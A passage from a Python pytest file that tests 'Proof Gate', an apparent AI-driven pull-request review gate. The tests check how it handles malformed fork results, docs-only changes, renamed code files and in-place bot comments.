    # Proof Gate on PR 500: results missing or in the wrong shape could be a fork dodging a finding: never a pass
    for proofs in ({"all": "clean"}, None):
        comment, status = run_fork_post(tmp_path, monkeypatch, ["src/a.py"], fork_found(), proofs)
        assert pg.FORK_GAP in comment and status["state"] == "failure", proofs
        (tmp_path / "proofs.json").unlink(missing_ok=True)
    # Proof Gate hunch on PR 500: a file that isn't JSON at all is the same gap, not a crash with no status
    (tmp_path / "proofs.json").write_bytes(b"\xff{not json")
    found = fork_found()
    (tmp_path / "findings.json").write_text(json.dumps(found), encoding="utf-8")
    comment, status = run_fork_post(tmp_path, monkeypatch, ["src/a.py"], found, None)
    assert pg.FORK_GAP in comment and status["state"] == "failure"
    (tmp_path / "proofs.json").unlink()
    (tmp_path / "proofs.json").mkdir()  # not even a file: still a gap with a status, not a crash
    comment, status = run_fork_post(tmp_path, monkeypatch, ["src/a.py"], found, None)
    assert pg.FORK_GAP in comment and status["state"] == "failure"
    (tmp_path / "proofs.json").rmdir()
    # a broken findings file is a gap with a status that isn't a pass, not a crash
    comment, status = run_fork_post(tmp_path, monkeypatch, ["src/a.py"], None, None)
    (tmp_path / "findings.json").write_text("{half", encoding="utf-8")
    comment, status = run_fork_post(tmp_path, monkeypatch, ["src/a.py"], None, None)
    assert pg.OUR_SIDE in comment and status["state"] == "pending"
    (tmp_path / "findings.json").unlink()
    # a finding with no test needs no results to be whole
    comment, status = run_fork_post(tmp_path, monkeypatch, ["src/a.py"], fork_found(test=None), None)
    assert pg.FORK_GAP not in comment and status["state"] == "success"
    # findings made for an older commit, or none at all: the review isn't whole, so it's never a quiet pass. But
    # main's side not reading it is our gap, not the fork's: the status waits (yellow), never red (12-15, bite
    # PR 506: GitHub's default policy blocked every pull_request_target run, and a contributor got our red)
    for found in (fork_found(sha="old0000"), None, {**fork_found(), "findings": [], "error": "no model answered"}):
        comment, status = run_fork_post(tmp_path, monkeypatch, ["src/a.py"], found, [])
        assert pg.OUR_SIDE in comment and status["state"] == "pending" and "our side" in status["description"]
        assert "Couldn't reach a reviewer" not in comment and "stays red" not in comment
        (tmp_path / "findings.json").unlink(missing_ok=True)


def test_an_error_answer_from_the_pulls_list_means_no_pull_request(monkeypatch):
    monkeypatch.setattr(pg, "http", lambda *a, **k: {"message": "Server Error"})
    assert pg.pr_for_head("o/r", "abc", "fan/r", "t") is None


def test_code_bits_in_a_finding_read_as_code_not_as_an_empty_field():
    # bite PR 501: front desk flagged a bare "{}" from a finding's sentence as a field the robot forgot to fill
    import importlib.util as iu
    team_spec = iu.spec_from_file_location("team", ROOT / ".github" / "team.py")
    team = iu.module_from_spec(team_spec)
    team_spec.loader.exec_module(team)
    found = {"findings": [{"file": "a.py", "line": 1, "severity": "bug", "test": "def test_x():\n    assert 0\n",
                           "claim": "load() returns {} instead of [] and None for `x or {}` when NaN"}],
             "models": ["m:free"]}
    for verdict in ("proven", "passes"):
        body, _ = pg.render(found, [{"n": 1, "verdict": verdict, "head_out": "", "file": "t.py", "cmd": "pytest"}],
                            False, "u", "Python")
        assert "returns `{}` instead of `[]` and `None` for `x or {}` when `NaN`" in body
        assert not any("empty field" in f for f in team.lint("github-actions[bot]", body)), verdict



def test_a_docs_only_pull_request_needs_no_reviewer_and_passes(tmp_path, monkeypatch):
    # 12-15, bite PRs 506/508/509 (README translations): no test can fail on prose or pictures
    assert pg.docs_only(["docs/i18n/README.es.md", "README.md", "assets/x.png", "LICENSE"])
    assert not pg.docs_only([]) and not pg.docs_only(["README.md", "src/a.py"]) and not pg.docs_only(["a.mdx.py"])
    # Proof Gate hunches on PR 510: a dependency list is not prose, and LICENSE.py is code
    for code in ("requirements.txt", "requirements-dev.txt", "docs/requirements.txt", "LICENSE.py", "AUTHORS.js",
                 "NOTICE_helpers.py"):
        assert not pg.docs_only([code]), code
    assert pg.docs_only(["LICENSE.md", "NOTICE", "docs/notes.txt"])
    comment, status = run_fork_post(tmp_path, monkeypatch, ["docs/i18n/README.fr.md", "README.md"], None, None)
    assert pg.DOCS_NOTE in comment and status["state"] == "success" and status["description"].startswith("Docs only")
    # prose next to a workflow change is still a change to how the run works
    comment, status = run_fork_post(tmp_path, monkeypatch, ["README.md", ".github/workflows/x.yml"], None, None)
    assert "can't vouch" in comment.lower() and status["state"] == "failure"
    # the same-repo path: find spends no model call on it
    asked = []
    monkeypatch.setattr(pg, "ask", lambda *a, **k: asked.append(1) or ("[]", "m:free"))
    monkeypatch.setattr(pg, "http", lambda m, url, *a, **k: (
        "diff --git a/README.md b/README.md\n+hola\n" if "accept" in k and "diff" in k["accept"]
        else {"title": "t", "head": {"sha": "h1"}, "base": {"sha": "b1"}}))
    out = tmp_path / "f.json"
    assert pg.main(["find", "7", str(out)]) == 0 and not asked
    found = json.loads(out.read_text(encoding="utf-8"))
    body, code = pg.render(found, [], False, "https://run", "Python")
    assert code == 0 and pg.DOCS_NOTE in body


def test_one_comment_per_pull_request_edited_in_place(monkeypatch):
    # 12-15 (CH): a stale "couldn't reach a reviewer" must be overwritten by the next run, never left beside it
    calls = []
    old = [{"id": 5, "user": {"type": "User", "login": "x"}, "body": f"{pg.MARK} quoted by a person"},
           {"id": 9, "user": {"type": "Bot", "login": "github-actions[bot]"}, "body": f"{pg.MARK}\nCouldn't reach"}]
    monkeypatch.setattr(pg, "http", lambda m, url, *a, **k: calls.append((m, url, a)) or (old if m == "GET" else {}))
    pg.upsert_comment("o/r", 7, "t", "new body")
    writes = [(m, u) for m, u, _ in calls if m != "GET"]
    assert writes == [("PATCH", "https://api.github.com/repos/o/r/issues/comments/9")]  # the bot's own, not the person's
    calls.clear()
    monkeypatch.setattr(pg, "http", lambda m, url, *a, **k: calls.append((m, url, a)) or ([] if m == "GET" else {}))
    pg.upsert_comment("o/r", 7, "t", "first")
    assert [m for m, u, _ in calls if m != "GET"] == ["POST"]


def test_a_code_file_renamed_to_markdown_is_not_docs_only(tmp_path, monkeypatch):
    # Proof Gate's proven bug on PR 510: only the new name was read, so src/a.py -> README.md skipped the model
    asked = []
    monkeypatch.setenv("PROOF_GATE_REPO", "o/r")
    monkeypatch.setenv("PROOF_GATE_CONFIG_ROOT", str(tmp_path))
    monkeypatch.setattr(pg, "providers", lambda *a, **k: [("OpenRouter", "k")])
    monkeypatch.setattr(pg, "ask", lambda *a, **k: asked.append(1) or ("[]", "m:free"))
    monkeypatch.setattr(pg, "http", lambda m, url, *a, **k: (
        "diff --git a/src/a.py b/README.md\nrename from src/a.py\nrename to README.md\n"
        if "accept" in k and "diff" in k["accept"] else {"title": "t", "head": {"sha": "h1"}, "base": {"sha": "b1"}}))
    out = tmp_path / "f.json"
    assert pg.main(["find", "7", str(out)]) == 0
    assert asked and not json.loads(out.read_text(encoding="utf-8")).get("docs_only")
